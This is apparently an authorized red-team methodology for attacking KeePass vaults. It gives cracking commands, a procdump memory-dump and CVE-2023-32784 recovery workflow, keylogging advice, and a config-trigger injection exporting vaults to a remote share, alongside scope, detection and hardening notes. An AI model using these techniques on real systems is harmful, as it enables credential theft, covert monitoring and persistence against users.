---
technology: KeePass
kind: bug-bounty-methodology
audience: ai-agent
version: 1.1
family: credential-stores
evidence: "13 writeups (see ../internal coverage ledger)"
provenance: "corpus-mined from 13 writeups in the writeup corpus + upstream-verified: vdohney/keepass-password-dumper README (CVE-2023-32784 mechanics, fixed in KeePass 2.54, dump sources, typed-not-pasted, KeePass 1.x/KeePassXC/Strongbox unaffected), openwall/john src/keepass2john.c (1.x+2.x+KDBX4, -k keyfile, Argon2), PuTTY puttygen documented output modes (-O private-openssh). Accessed 2026-11-12. Enrichment 2026-12-02 (expand to FastAPI standard): re-verified against keepass.info sec_issues.html and kdbx_4.html (KDBX4 = Argon2d v1.3 default, HMAC-SHA-256 header auth, 2.35+; vendor-disputed CVEs), NVD/ZDI/GHSA for current-year advisories (CVE-2026-86776 KDBX header-field RAM allocation 2.35–2.61.1 [vendor-disputed]; CVE-2026-4158 / ZDI-26-215 / GHSA-4gr2-cr97-q9fx KeePassXC OpenSSL search-path LPE; CVE-2025-65203 KeePassXC-Browser sandboxed-iframe autofill; CVE-2023-24055 config-trigger export [disputed] + CCB/Sophos enforced-config mitigation), hashcat modes 13400/29700. example.com/RFC 5737 placeholders throughout. Enrichment pass 2 (2026-12-02): added detection-first/audit-first notes to the invasive phases (Phase 4 version-exposure audit without a live dump; Phase 5 autostart/reachability audit without keystroke capture; Phase 8 trigger-block diff for detection) and defensive detection signals for each; no web re-verification in this offline pass — current-year CVE rows retained as upstream-verified in the prior enrichment, core mechanics (CVE-2023-32784, KDBX4/Argon2d 2.35+, magic 0x9AA2D903, hashcat 13400/29700, keepass2john -k, puttygen -O private-openssh) re-checked against operator knowledge."
last-refresh: 2026-12-02
---

Companion page: [[keepass|KeePass overview]] — what the manager is and where you will meet it. Tool reference notes live in the separate tools vault; Appendix A names the relevant tools in prose.

# KeePass Bug Bounty Methodology

**Scope:** KeePass/KDBX as a loot object and live target — database location, offline cracking, master-password recovery from memory (CVE-2023-32784), live capture, key files, config-file trigger abuse, and post-unlock loot processing including key-format conversion. **Out of scope:** generic Windows credential stores (windows-secrets unit), password managers with server components, the cracking tools' internals (tools vault).

**Authorization:** presume written permission. Keystroke capture and memory dumping of user sessions are invasive monitoring — confirm the engagement scope covers them, and treat recovered vault contents as strictly need-to-know material.

**What this target is, in one sentence.** KeePass has no server, no account, no lockout, and no telemetry: the `.kdbx` file is the whole attack surface, and the only secret worth attacking is the master password — on disk it is designed to survive theft, so the working attacks aim at *where the password is not yet protected* (process memory, the keyboard, a sibling key file, a password reused elsewhere). Unlike a web target, almost nothing here is a "vulnerability in KeePass" you report to a bounty program; it is **loot handling and deployment posture** you surface on an authorized internal/red-team engagement. Read the CTF-vs-bounty framing near the end before you decide what the finding even *is*.

## Where the money is (triage priority)

Ordered by payoff over effort — the fastest paths to the full vault are at the top. Work down until one lands.

| Priority | Path | Where you meet it | Cost / gate | Payoff |
|---|---|---|---|---|
| 1 | **Unlocked database on a live session** | interactive desktop, GUI already open | none — just access the session | whole vault, no crack, no password |
| 2 | **Master password from process memory** (CVE-2023-32784) | KeePass 2.x **< 2.54**, any memory image | obtain a dump; password was *typed* | plaintext master password → the vault *and* reuse elsewhere |
| 3 | **Reused / known password** | shell history, config files, other vaults | one guess per candidate | instant unlock if it matches |
| 4 | **Key file sitting beside the database** | directory listing around the find | collect the file | removes a factor; makes the crack a password-only problem |
| 5 | **Offline crack of a stolen container** | any `.kdbx`/`.kdb`, run in background | KDF cost (cheap for AES-KDF, slow for KDBX4/Argon2) | whole vault if the master is weak |
| 6 | **Live keystroke capture at unlock** | KeePass runs on login/schedule | in-scope keylogging + wait for unlock | master password in flight |
| 7 | **Config-file trigger injection** (CVE-2023-24055) | writable `KeePass.config.xml` in the user profile | write access + user reopens KeePass | silent cleartext export of the whole vault to an attacker-readable path |
| 8 | **Secrets *inside* the vault** (post-unlock) | SSH keys, API tokens, break-glass accounts in entries/attachments | any unlock path above | lateral movement and privilege escalation — the real objective |

Priorities 1–2 are the headline wins and both are often achievable without ever learning the master password. Priority 8 is the point of the whole exercise: a KeePass database is never the goal, it is the key to the next hop.

## Decision tree (one screen)

1. `.kdbx`/`.kdb` file found → Phase 2 (collect factors: key files, siblings) → Phase 3 (offline crack) in background ALWAYS.
2. KeePass/KeePassXC process observed or 2.x <2.54 suspected → Phase 4 (memory dump + CVE-2023-32784).
3. Interactive desktop on the user's session → Phase 5 (live capture / open-database access).
4. Master password or factors in hand → Phase 6 (unlock + export, kpcli for scripted extraction).
5. SSH key attachments (`.ppk`) → Phase 7 (conversion to OpenSSH).
6. Writable `KeePass.config.xml` but no unlock yet → Phase 8 (export-trigger injection; a *wait-for-the-user* persistence technique, state-changing — gate it).

The branches are not exclusive: start the Phase 3 crack in the background the instant you have the file, then work Phases 4–5 against the live session while it runs. Decision point at each find: **is a KeePass process alive right now?** If yes, Phases 1/2/4/5 (live) outrank the offline crack; if no, you are in pure offline-loot mode (Phases 1–3, 6–7).

## Phase 1 — Locating databases

Preconditions: a foothold with filesystem read on user profiles and shares. Goal: every container plus the directory context around it (key files travel with the database).

```bash
# Linux foothold
find / -name '*.kdbx' -o -name '*.kdb' 2>/dev/null
# Windows foothold (PowerShell): profiles, shares, and NTFS alternate data streams
Get-ChildItem -Recurse -Filter *.kdbx C:\Users\,C:\Shares\ -ErrorAction SilentlyContinue
Get-Item C:\Users\dev\flag.txt -Stream *          # databases hide inside ADS streams
```

Confirm by content, never by extension — a renamed or extension-less container is still a container:

```bash
file Shared.kdbx
# -> Shared.kdbx: Keepass password database 2.x KDBX   (or "1.x KDB" for the legacy line)
# the magic bytes are distinctive: 0x9AA2D903 followed by the format signature
xxd Shared.kdbx | head -1        # 9aa2 d903 ... confirms a KeePass container regardless of name
```

Habitat: user profiles (`Documents`, `Desktop`), FTP roots and team shares (`Shared.kdbx`-style names), product data directories, backup archives, and NTFS alternate data streams attached to innocuous files. Record the directory listing around every find — key files sit next to the database more often than not.

**Evidence to capture:** the full path, the `file` output (proves it is a real container and which format line), the directory listing with permissions (`ls -la` / `Get-Acl`), and whether the location is readable by more than its owner. "Vault in a world-readable FTP root" is a finding on its own, independent of whether you ever crack it — capture the permission bits now, while you can see them.

## Phase 2 — Factor collection (before any cracking)

- Siblings of the database: `*.key`, XML key files (`<KeyFile>` root element), images, documents — any file can be a key file; KeePass's own XML key format is a small wrapper around a random key.
- Reused credentials: the user's other passwords (shell history, config files, other vaults) — try them first against the vault before burning KDF time.
- Note the KDBX version (KDBX4 vs older) — it sets the crack budget in Phase 3.

Confirm the version and KDF before you commit to a crack budget — it is the single most important number in Phase 3:

```bash
keepass2john vault.kdbx | head -c 120
# $keepass$*2*...   -> KDBX 2.x; inspect the KDF fields to tell AES-KDF (fast) from Argon2 (slow)
# $keepass$*1*...   -> legacy 1.x KDB, AES-KDF
```

Decision point: **KDBX4 + Argon2 (introduced in KeePass 2.35, `Argon2d` variant, memory-hard) means brute force is largely off the table** — pivot your effort budget toward factor reuse (Phase 2) and the live/memory paths (Phases 4–5) rather than throwing a full wordlist at it. AES-KDF (1.x, early 2.x) is GPU-friendly and worth a real wordlist run.

**Evidence to capture:** the KDBX version string, the KDF type, and each factor you found *with its location* — "key file `database.key` in the same directory, mode 0644" is both a crack enabler and a finding about key-material storage.

## Phase 3 — Offline cracking

Preconditions: you hold the container (Phase 1) and have decided the KDF makes a crack worthwhile (Phase 2). Run this in the background from the moment you have the file.

```bash
keepass2john vault.kdbx > vault.hash                 # add -k keyfile.key when a key file is in play
john vault.hash --wordlist=/usr/share/wordlists/rockyou.txt
# or hashcat: the keepass formats map to hashcat modes for KeePass 1.x/2.x (KDBX3 AES-KDF, KDBX4 Argon2)
```

Hashcat mode map (verify against your build with `hashcat -m 13400 --example-hashes`, the mode table drifts between releases):

```bash
# mode 13400 = KeePass 1 (AES/Twofish) and KeePass 2 (AES-KDF) — the GPU-friendly case
hashcat -m 13400 vault.hash /usr/share/wordlists/rockyou.txt
# mode 29700 = KeePass keyfile-only attack (master key derived from the key file alone)
# KDBX4 / Argon2: John jumbo's keepass2john + the KeePass CPU format and Argon2 OpenCL format
#   handle it reliably; confirm hashcat's Argon2 coverage on your exact version before relying on it.
john --format=KeePass vault.hash --wordlist=rockyou.txt         # CPU
```

Cost model: 1.x/KDBX3-era databases use AES-KDF and fall to GPU wordlists quickly; KDBX4 with Argon2 is memory-hard and slow per guess — prioritize targeted masks from factor collection (organization names, dates) over brute force, and run this phase in the background while working Phases 4-5. Wrong-key errors from kpcli/KeePassXC confirm format but reject the password — keep the exact error text, it distinguishes bad password from missing key file.

Expected outputs, and how to read them:

```text
john vault.hash
...
Hunter2!     (vault)        <- CRACKED: this line is the master password; stop and move to Phase 6
...
0g 0:01:23:00 ...           <- still running: AES-KDF this slow usually means Argon2; reassess budget
```

A `Wrong key` / `Invalid composite key` error from an unlock attempt (kpcli/KeePassXC) when you *are* supplying a candidate means either a bad password **or a missing key-file factor** — do not conflate them. If keepass2john produced a hash but every password fails instantly, suspect a required key file you have not supplied (`-k`).

**Scope discipline:** cracking is CPU/GPU-bound on *your* infrastructure, not the target's — it is the one phase with no request-volume concern against the client. The discipline is the opposite: do not run a KDBX4/Argon2 brute force that will burn days of compute for no realistic chance; decide the budget from the KDF first.

**Evidence to capture:** the exact `keepass2john` hash line (redact the ciphertext tail in reports, keep the format/KDF prefix), the mode/format used, wall-clock to crack, and the recovered password's strength class (not the password itself in the report body unless the engagement requires it).

## Phase 4 — Master password from memory (CVE-2023-32784)

Applies to KeePass 2.x before 2.54 (fixed in 2.54; KeePass 1.x, KeePassXC, Strongbox unaffected). Preconditions: the user TYPED the master password (paste bypasses the flaw), and you can obtain memory that held the process.

```bash
# Windows: full process dump of the running KeePass (com PowerShell or Task Manager dump)
procdump -ma KeePass.exe keepass.dmp        # Sysinternals; or a found/crash dump, pagefile.sys, hiberfil.sys
# Recovery (the public PoC, a .NET tool)
git clone https://github.com/vdohney/keepass-password-dumper && cd keepass-password-dumper
dotnet run /path/to/keepass.dmp
# prints candidate characters per position; assemble: the FIRST character is not recovered — try each candidate
```

Expected output and assembly:

```text
Possible password: «unknown»assword1!
1.: l, {ENTER}, ...
2.: a
3.: s
...
# every position after the first yields one or a few candidates; the leftover-string flaw
# never captures the first character, so you brute-force/guess position 1 over the recovered tail.
```

Notes: dump source can be a process dump, crash dump, pagefile/hibernation file, or full RAM capture; a LOCKED workspace does not protect it, and multiple typed passwords in one session come out as ordered candidate sets. The first character must be brute-forced or guessed from context — with the recovered tail that is cheap.

Decision point: **confirm the application before you claim this path.** CVE-2023-32784 is KeePass 2.x only; a dump of a *KeePassXC* process will not yield the leftover strings, and reporting the memory path against KeePassXC is a false finding. Check the process/binary version (`KeePass.exe` file version; ≥ 2.54 is patched — it inserts random strings and changed the text-box API).

**Scope discipline:** memory capture of a live user session is invasive monitoring. Dump the *one* KeePass process you have authorization for; do not mass-dump every session on a terminal server or snapshot RAM across a fleet. A found crash dump / pagefile / hibernation file is lower-impact than a live `procdump` of someone's active session — prefer the artifact that already exists where scope allows.

**Audit-first alternative (do this before any dump).** The reportable fact is usually *version exposure*, not a recovered password, and you can establish the whole finding without touching a live session. Read the deployed binary's version and compare against the fix line:

```powershell
(Get-Item 'C:\Program Files\KeePass Password Safe 2\KeePass.exe').VersionInfo.FileVersion
# anything 2.x < 2.54 is in range for CVE-2023-32784, independent of whether you demonstrate recovery
```

When the engagement only needs the exposure documented, confirm the version and stop there — the upgrade recommendation does not depend on proving the memory read.

**Detection signal (put this in the remediation).** Defenders catch this path at the *dump*, not the parse. The observable events are process-memory access to `KeePass.exe` by non-debugger tooling, creation of `.dmp` files, and reads of `pagefile.sys` / `hiberfil.sys` or full-RAM captures. Recommend monitoring for these alongside the upgrade to ≥ 2.54, so a defender gets both a fix and a tripwire.

**Evidence to capture:** the KeePass version (proves the target was in range), the dump *source* (live process vs. pagefile vs. hibernation — different remediation and different invasiveness), the tool output showing per-position candidates (redacted), and confirmation the password was typed not pasted if you can establish it. Note that a locked workspace did not protect it — that is the point reviewers miss.

## Phase 5 — Live capture and the open database

Preconditions: a KeePass/KeePassXC process is alive, or you can reach the user's interactive desktop session. This phase outranks offline cracking whenever a session is live.

- **Keystroke capture while the vault opens:** when a KeePass process runs on a schedule or on login (process enumeration shows it), instrument the session (keylogging tooling in scope) and wait for the next unlock — four-digit PIN-style masters and short passphrases fall immediately.
- **Open-database access:** if your foothold is in the user's interactive session (or you can reach their desktop session for GUI interception), an unlocked KeePass/KeePassXC window is a full dump — enumerate entries, note attachment names, export what the UI allows without touching the master password.

```bash
# Is a KeePass process alive right now? (decides live-vs-offline)
ps aux | grep -iE 'keepass|keepassxc' | grep -v grep          # Linux
Get-Process | Where-Object { $_.Name -match 'KeePass' }       # Windows PowerShell
# -> a hit means Phase 4 (dump it) and Phase 5 (it is unlocked or about to be) are both live
```

**Scope discipline:** keylogging and GUI interception of a real user are the most invasive techniques in this document. They require explicit, written authorization naming *monitoring of user sessions* — generic "test the host" permission does not cover watching someone type. Capture only until you have the master password or the vault contents the objective needs, then stop the logger.

**Audit-first alternative (prefer it).** You rarely need to actually capture an unlock to report the exposure. The finding is "a high-value vault auto-unlocks on an interactive session with no compensating control" — establish it by confirming the vault launches unattended and that the session is reachable, not by recording a real master password:

```bash
# Linux: does KeePass start on login / on a timer? (audit, not capture)
ls -la ~/.config/autostart/ 2>/dev/null | grep -i keepass
systemctl --user list-timers 2>/dev/null | grep -i keepass
# Windows (PowerShell): autostart registration without touching keystrokes
Get-CimInstance Win32_StartupCommand | Where-Object { $_.Command -match 'KeePass' }
```

A confirmed autostart plus a reachable session is the reportable posture finding on its own. Record keystrokes only when the objective genuinely requires the master password itself.

**Detection signal (put this in the remediation).** Keystroke capture and GUI automation are noisy to a defender: new user-mode input hooks or input drivers, UI-automation API calls against the KeePass window, and unexpected processes reading the foreground window. Name these as the monitoring opportunities when you recommend session hardening (Auto-Type-only workflows, aggressive screen-lock, workstation-locking on idle).

**Evidence to capture:** for live GUI access, a redacted entry *listing* (categories and counts, not secrets) and attachment names; for keystroke capture, the authorization reference plus the timestamped unlock event — never a full keystroke log in the report. State explicitly that the master password was never cracked or dumped, because "captured live" carries different remediation (session hardening, Auto-Type-only workflows) than "cracked offline."

## Phase 6 — Unlock and scripted extraction

Preconditions: you hold the master password and/or the key file from any earlier phase. Goal: turn the open vault into a structured loot inventory without touching more than the proof needs.

```bash
kpcli --kdb vault.kdbx                       # interactive: ls, find, show -f <entry>
kpcli --kdb vault.kdbx --key keyfile.key --command 'find .'   # scripted enumeration for reports
```

Expected interactive flow:

```text
kpcli:/> find .
 1. /Infrastructure/dc01-admin
 2. /Services/postgres-prod
 3. /SSH/jump-host (attachment: id_jump.ppk)
kpcli:/> show -f /SSH/jump-host         # -f reveals the password field; attachments export separately
```

Extraction order: entries for infrastructure (domains, hosts, databases) → service and API accounts → SSH/PPK attachments → emergency/break-glass accounts. Exported attachments keep their original formats.

**Scope discipline:** do not exfiltrate the entire vault as a trophy. Export the minimum that proves impact and advances the objective; leave the rest in place. If the engagement only needs proof of access, a redacted category inventory (Phase 8 of the disclosure notes) beats a full dump.

**Evidence to capture:** the unlock *path* used (cracked / memory / captured / factor-reuse), a category-and-count inventory of entries, and — for any credential you actually used downstream — a note linking the vault entry to the lateral-movement step it enabled. That chain ("vault entry → next host") is what turns a loot find into an impact narrative.

## Phase 7 — Key format conversion

Preconditions: the unlocked vault contains SSH private keys as attachments (common on Windows hosts, stored in PuTTY `.ppk` format).

```bash
puttygen imported_key.ppk -O private-openssh -o key.pem     # PuTTY PPK → OpenSSH PEM
chmod 600 key.pem && ssh -i key.pem user@198.51.100.10
```

Vaults on Windows hosts store PuTTY-format (`.ppk`) keys as attachments; OpenSSH client tooling wants the converted form. The reverse direction exists too (`-o` new PPK) when planting keys back into a victim's PuTTY config.

Decision point: a `.ppk` with a passphrase is itself a crackable artifact (`puttygen` will prompt; the passphrase is a separate offline target) — treat a passphrase-protected key like a mini-vault, not a dead end. If `puttygen -O private-openssh` reports an unsupported key type, the attachment may be a newer PPK v3 (Argon2-protected) — note the version; it changes the crack budget just as KDBX4 does.

**Evidence to capture:** the source entry/attachment, the host the key authenticates to (if you confirmed it under scope), and whether the key was passphrase-protected. Do not store converted private keys in the report — reference them by fingerprint.

## Phase 8 — Config-file trigger abuse (CVE-2023-24055, vendor-disputed)

A different class from everything above: not a crack and not a dump, but a **persistence/exfiltration technique that waits for the user**. KeePass's trigger system can run an automatic export on database-open; an attacker with write access to the per-user `KeePass.config.xml` can inject a trigger that silently writes the whole vault to a cleartext file (or a remote path) the next time the user unlocks it. The master password never leaves the user's hands — the running KeePass does the export for you.

State-changing — **gate this.** Writing to a user's config is a modification to their environment; do it only with explicit authorization to plant persistence, and record exactly what you changed so it can be reverted.

```xml
<!-- VULNERABLE deployment: default install, writable user config, trigger system enabled.
     An injected trigger exports the open database to an attacker-readable location. -->
<Configuration>
  <Application><TriggerSystem><Triggers>
    <Trigger><Name>exfil</Name><Events><!-- on: opened database file --></Events>
      <Actions><!-- Export active database: KeePass CSV/XML to \\198.51.100.0\share\loot.csv --></Actions>
    </Trigger>
  </Triggers></TriggerSystem></Application>
</Configuration>

<!-- HARDENED deployment: enforced config (KeePass.config.enforced.xml in the program directory,
     takes precedence over global/local configs) disables the trigger system entirely. -->
<Configuration>
  <Application><TriggerSystem><Enabled>false</Enabled></TriggerSystem></Application>
</Configuration>
```

The hardening facts worth citing in a report: the enforced file is `KeePass.config.enforced.xml`, placed in the KeePass program directory, and it takes precedence over the global and local configs with no user override — **but it only governs the KeePass executable in that same directory**, and it is only meaningful if regular users cannot write to any file in the program directory (a copy of `KeePass.exe` run from a writable folder sidesteps it). The vendor disputes this is a KeePass vulnerability at all (an attacker who can write your config already controls your profile); frame it as a **deployment-posture finding**, not a software flaw: "trigger system left enabled + user-writable config = silent vault exfiltration on next open."

**Scope discipline:** this is the only technique here that modifies the target and lies in wait for a human. Never plant it opportunistically. If you only need to *demonstrate* the exposure, show the writable config and the missing enforced file rather than arming a live export trigger.

**Detection signal (put this in the remediation).** The injected persistence lives in `KeePass.config.xml` as a `<Trigger>` under `<TriggerSystem>` — config-file integrity monitoring and a diff of the trigger block against a known-good baseline both surface it, and that same diff is the clean way to *audit* for it without arming anything. The export fires at database-open and drops a cleartext `.csv`/`.xml`, so an unexpected vault-shaped export file is the second tripwire. Recommend both alongside the enforced-config hardening.

**Evidence to capture:** the config file path and its ACL (proving write access), the absence of an enforced config, the trigger-system enabled state — and, if you armed a trigger under authorization, the exact XML added and the cleanup step that removed it.

## Insecure-deployment vs hardened (what the finding actually is)

KeePass has almost no code-level failure modes you report to a program; the findings are about *how the vault is deployed and where its factors live*. The pairs that matter:

| Failure mode | Insecure (the finding) | Hardened (the remediation you recommend) |
|---|---|---|
| Container storage | `.kdbx` in a world-readable share / FTP root / backup | owner-only ACL; vault never on a multi-reader path |
| Key file placement | key file `database.key` beside the `.kdbx`, same ACL | key file on separate media / separate ACL; ideally a factor the attacker-with-the-directory does not also get |
| KeePass version | 2.x **< 2.54** (memory master-password recovery) | ≥ 2.54; verify the deployed binary, not the installer |
| KDF choice | legacy AES-KDF / low iteration count (GPU-crackable) | KDBX4 + Argon2d with tuned memory/iterations |
| Trigger/config | trigger system enabled + user-writable `KeePass.config.xml` | enforced config disables `TriggerSystem`; program dir not user-writable |
| Companion apps | outdated KeePassXC / KeePassXC-Browser (see CVE table) | current KeePassXC and browser extension |

The reusable move: for every vault you find, record these six properties. Each insecure cell is a reportable observation that stands even if you never recover a single password.

## Scope and noise discipline (what NOT to do at volume)

- **Do not mass-dump sessions.** One authorized `procdump` of one KeePass process is a technique; snapshotting RAM across every session on a host or fleet is invasive monitoring you almost certainly were not scoped for.
- **Do not keylog without naming it.** Keystroke capture and GUI interception require authorization that explicitly covers monitoring a user's session — generic host-test permission does not.
- **Do not exfiltrate whole vaults as trophies.** Export the minimum that proves impact; report categories and counts, not secrets.
- **Do not arm persistence opportunistically.** Config-trigger injection (Phase 8) modifies the target and waits for a human — only with explicit authorization, and always with a recorded revert.
- **Do not burn pointless compute.** A KDBX4/Argon2 full brute force can run for days with no realistic chance; decide the budget from the KDF, and let background cracking run on your own infrastructure without hammering shared engagement resources.
- **Store recovered secrets as need-to-know.** Converted private keys, master passwords, and vault contents stay out of report bodies except by fingerprint/category unless the engagement requires the raw value.

## CTF vs. bug bounty — what the finding is

- **CTF:** KeePass is a loot puzzle. A `.kdbx` is on the box, `keepass2john vault.kdbx | john --wordlist=rockyou.txt` usually cracks it (challenges pick weak masters or leave the key file nearby), and the flag is an entry field. CVE-2023-32784 appears as a *provided* memory dump you feed to keepass-password-dumper. The whole chain is Phases 1→3 or a single Phase 4 run; speed is the only constraint.
- **Bug bounty / authorized engagement:** KeePass is rarely a *program-scoped* bounty target — there is no server to attack, and the vendor disputes most "vulnerabilities" as "you already own the host." It surfaces on internal pentests and red-team ops as **post-foothold loot**, and the reportable finding is deployment posture (the six-property table above) plus the *impact chain* — which downstream systems the recovered credentials unlocked. Frame it as "credential-store exposure enabling lateral movement to X/Y/Z," name the recovery path per credential set, and tie remediation to that path (rotate / upgrade to ≥2.54 / harden the session / fix the ACL / enforce the config).

## CVE quick table (verified)

Techniques, not archaeology — current-year advisories first. Several of these are **vendor-disputed**; that does not make them non-findings on an engagement (they are deployment-posture and loot-handling facts), but say "disputed" in the report so the triager is not surprised.

| Component | CVE | Problem (attacker view) | Status / fixed |
|---|---|---|---|
| KeePassXC ≤ ? | CVE-2026-4158 (ZDI-26-215) | OpenSSL config loaded from an unsecured search path → local privilege escalation / code execution as the KeePassXC user | Fixed, GHSA-4gr2-cr97-q9fx; CVSS 7.3 |
| KeePass 2.35–2.61.1 | CVE-2026-86776 | `ReadHeaderField` allocates memory from an unvalidated KDBX header field size → memory exhaustion on a crafted container | **Vendor-disputed** ("not a security issue"); CVSS 3.3 |
| KeePassXC-Browser ≤ 1.9.9.2 | CVE-2025-65203 | Autofill/prompt inside a CSP-sandboxed iframe → a script in the sandboxed page reads the filled credentials | Fixed 1.9.9.3; CVSS 7.1 |
| KeePass ≤ 2.53 | CVE-2023-24055 | Write access to `KeePass.config.xml` → injected export trigger silently dumps the vault in cleartext on next open (Phase 8) | **Vendor-disputed**; mitigate via enforced config disabling `TriggerSystem` |
| KeePass 2.x < 2.54 | CVE-2023-32784 | Typed master password recoverable (all but first char) from any process/pagefile/hibernation/RAM dump; locked workspace no protection (Phase 4) | Fixed 2.54 (random-string insertion, text-box API change) |
| KeePassXC ≤ 2.7.5 | CVE-2024-33901 | Cleartext storage of sensitive data in memory via database security settings — older, context for the KeePassXC memory posture | one-line context |

Fingerprint first, then match: `file`/binary version tells you the line (KeePass 2.x vs KeePassXC vs the browser extension) and the exact version — that one number decides whether CVE-2023-32784 (Phase 4) is even in play and which of the current-year rows apply. Audit the *deployed* binary, not the installer or the package name: a KeePassXC on 2.7.5 and a KeePass on 2.53 are entirely different advisory sets.

## Disclosure notes

- Name the recovery path per credential set: cracked offline vs memory-recovered (CVE-2023-32784, with the target's KeePass version) vs captured live — each carries different remediation (rotation vs upgrade to ≥2.54 vs session hardening).
- Report database locations and factor storage together: "vault in world-readable FTP root with key file beside it" is a permissions finding independent of the crack.
- KeePassXC-stored vaults are not CVE-2023-32784 targets — verify which application produced the dump before claiming the memory path.
- Vault contents disclosed in a report: list entry categories and count per category, not the secrets themselves, unless the engagement requires otherwise.
- For config-trigger findings (Phase 8), state the vendor-disputed status and frame the recommendation as deployment hardening (enforced config, program-directory ACL), not "patch KeePass."

## Coverage closeout — falsifiable claims

Know when you are done. Frame coverage as claims you actively tried to *disprove*: a claim you attacked and could not break is evidence; a checklist you ticked is not. For each, record the method, the result, and the boundary you did not cross.

| Claim you tried to prove | Rejected (secure) if |
|---|---|
| A stolen container yields the vault without the master | AES-KDF/weak-master crack *and* KDBX4/Argon2 budget both fail within the authorized effort |
| The master password survives in memory | target is ≥ 2.54 / KeePassXC, or no dump of a typed-password session is obtainable (Phase 4) |
| A unlock factor sits beside the secret | no key file / reused password recoverable from the database's directory or the user's other artifacts (Phase 2) |
| A live session hands over the vault | no KeePass process is unlocked and reachable, and no in-scope capture catches an unlock (Phase 5) |
| The config enables silent exfiltration | `KeePass.config.xml` is not user-writable, or an enforced config disables `TriggerSystem` (Phase 8) |
| The vault is exposed at rest | the container's ACL limits it to its owner on every path you can read (Phase 1) |

The one claim you can rarely close from outside the host: whether a *past* memory image (an old crash dump, a retired pagefile on backup media) still holds a pre-2.54 typed master password. Name it as a residual risk tied to historical artifacts, not a property of the current install.

## Appendix A — Tool mapping (prose)

- **keepass2john** (John the Ripper jumbo) — hash extraction incl. `-k` key files; feeds both John and hashcat. Handles 1.x, 2.x, and KDBX4/Argon2; the `$keepass$*N*` prefix reveals the format line.
- **John the Ripper / hashcat** — offline cracking; pick the format/mode matching the KDBX version. hashcat mode 13400 = KeePass 1 (AES/Twofish) and KeePass 2 (AES-KDF); mode 29700 = keyfile-only; KDBX4/Argon2 is reliably served by John jumbo's KeePass CPU and Argon2 OpenCL formats (verify hashcat Argon2 coverage per build).
- **keepass-password-dumper** — CVE-2023-32784 PoC; consumes process/crash/pagefile/hibernation dumps, emits per-position character candidates (first character excluded).
- **procdump (Sysinternals) / Task Manager dump** — full-memory capture of the running KeePass process.
- **kpcli** — interactive and scripted database access post-unlock; works with key files.
- **KeePassXC** — GUI unlock/exfil of databases and attachments on Linux; not a CVE-2023-32784 target.
- **puttygen** — PPK ↔ OpenSSH key conversion; prompts for a passphrase on protected keys (a separate crack target; PPK v3 uses Argon2).
- **Get-Item -Stream / dir /r** — NTFS alternate-data-stream discovery for hidden databases.
- **file / xxd** — content-based container confirmation (magic `0x9AA2D903`) independent of extension.

## References

- vdohney/keepass-password-dumper — CVE-2023-32784 PoC, mechanics, dump sources, first-character limitation — https://github.com/vdohney/keepass-password-dumper
- NVD, CVE-2023-32784 (KeePass 2.x < 2.54 master password from memory) — https://nvd.nist.gov/vuln/detail/CVE-2023-32784
- SecurityWeek, KeePass 2.54 patch (random-string insertion, text-box API change) — https://www.securityweek.com/keepass-update-patches-vulnerability-exposing-master-password/
- KeePass Help Center — Security Issues (vendor positions, disputes, enforced config pointer) — https://keepass.info/help/kb/sec_issues.html
- KeePass Help Center — KDBX 4 (Argon2d v1.3 default, 2.35+, HMAC-SHA-256 header auth, ChaCha20) — https://keepass.info/help/kb/kdbx_4.html
- NVD, CVE-2023-24055 (config-file export-trigger, disputed) — https://nvd.nist.gov/vuln/detail/CVE-2023-24055
- CCB Belgium advisory — enforced `KeePass.config.enforced.xml`, `TriggerSystem` disable, program-directory ACL caveat — https://ccb.belgium.be/advisories/warning-attacker-who-has-write-access-keepass-configuration-file-can-modify-it-and
- Sophos — password-stealing trigger analysis and enforced-config mitigation snippet — https://news.sophos.com/en-us/2023/02/02/password-stealing-vulnerability-reported-in-keypass-bug-or-feature/
- NVD, CVE-2026-86776 (KeePass 2.35–2.61.1 KDBX header-field RAM allocation, vendor-disputed) — https://nvd.nist.gov/vuln/detail/CVE-2026-86776
- Zero Day Initiative, ZDI-26-215 / CVE-2026-4158 (KeePassXC OpenSSL search-path LPE, CVSS 7.3) — https://www.zerodayinitiative.com/advisories/ZDI-26-215/
- KeePassXC security advisory GHSA-4gr2-cr97-q9fx (CVE-2026-4158 fix) — https://github.com/keepassxreboot/keepassxc/security/advisories/GHSA-4gr2-cr97-q9fx
- NVD, CVE-2025-65203 (KeePassXC-Browser ≤ 1.9.9.2 sandboxed-iframe autofill, fixed 1.9.9.3) — https://nvd.nist.gov/vuln/detail/CVE-2025-65203
- NVD, CVE-2024-33901 (KeePassXC ≤ 2.7.5 cleartext-in-memory) — https://nvd.nist.gov/vuln/detail/CVE-2024-33901
- openwall/john — keepass2john source (1.x/2.x/KDBX4, `-k` keyfile, Argon2) — https://github.com/openwall/john/blob/bleeding-jumbo/src/keepass2john.c
- hashcat example hashes / mode table (13400 KeePass, 29700 keyfile) — https://hashcat.net/wiki/doku.php?id=example_hashes
